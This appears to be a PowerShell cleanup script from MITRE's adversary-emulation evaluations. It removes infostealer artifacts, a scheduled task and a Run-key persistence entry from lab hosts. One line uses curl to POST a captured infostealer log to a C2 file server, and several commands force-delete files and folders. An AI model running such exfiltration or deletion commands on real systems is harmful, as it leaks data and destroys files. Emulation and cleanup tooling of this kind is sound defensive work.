# ---------------------------------------------------------------------------
# scenario1cleanup.ps1 - Cleans up hosts for Scenario 1.
#      Run this on the domain controller as evals_domain_admin

# Copyright 2020-2026 MITRE. Approved for public release. Document number 26-2680.
# Licensed under the Apache License, Version 2.0 (the 'License'); you may not use this file except in compliance with the License. You may obtain a copy of the License at

# http://www.apache.org/licenses/LICENSE-2.0

# Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an 'AS IS' BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

# This project makes use of ATT&CK®
# ATT&CK Terms of Use - https://attack.mitre.org/resources/terms-of-use/ 

# Usage: powershell -file scenario1cleanup.ps1
#                           -FileServer [C2 file server base endpoint]

# --------------------------------------------------------------------------- 

Param(
    [Parameter(Mandatory=$true)][String]$FileServer
)

Write-Host "[Cleanup] Cleaning up dimetrodon";
Invoke-Command -ComputerName dimetrodon -ScriptBlock {
    # Upload infostealer log file
    Write-Host "[Cleanup dimetrodon] Uploading infostealer log file";
    curl.exe -k -X POST "$FileServer/uploads" -H "filename:limusaurus.log.enc" --data-binary "@C:\users\public\limusaurus.log";

    # Delete infostealer artifacts
    Write-Host "[Cleanup dimetrodon] Removing infostealer artifacts";
    cmd /c "cd C:\users\esattler\AppData\Local\Temp && rmdir /s /q 38190769 & del /f Action Capture Exposed Falange Financial Gain Knitting Medicine Pepper Tooling *.pst captchalogs.txt PartyStopped.exe X12.zip";
    rm -force "C:\users\public\limusaurus.log";
}

Write-Host "[Cleanup] Cleaning up $hostname";
rm -force -recurse "C:\Users\esattler\dark";
rm -force "C:\Users\esattler";
rm -force "C:\Users\esattler\archive.rar";
schtasks /Delete /TN TVRestoration /f;
rm -force "C:\Installer";
rm -force "C:\Users\esattler\bary.exe";
reg delete "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "kjasd" /f;
rm -force "C:\Users\Administrator\Desktop\ba.exe";
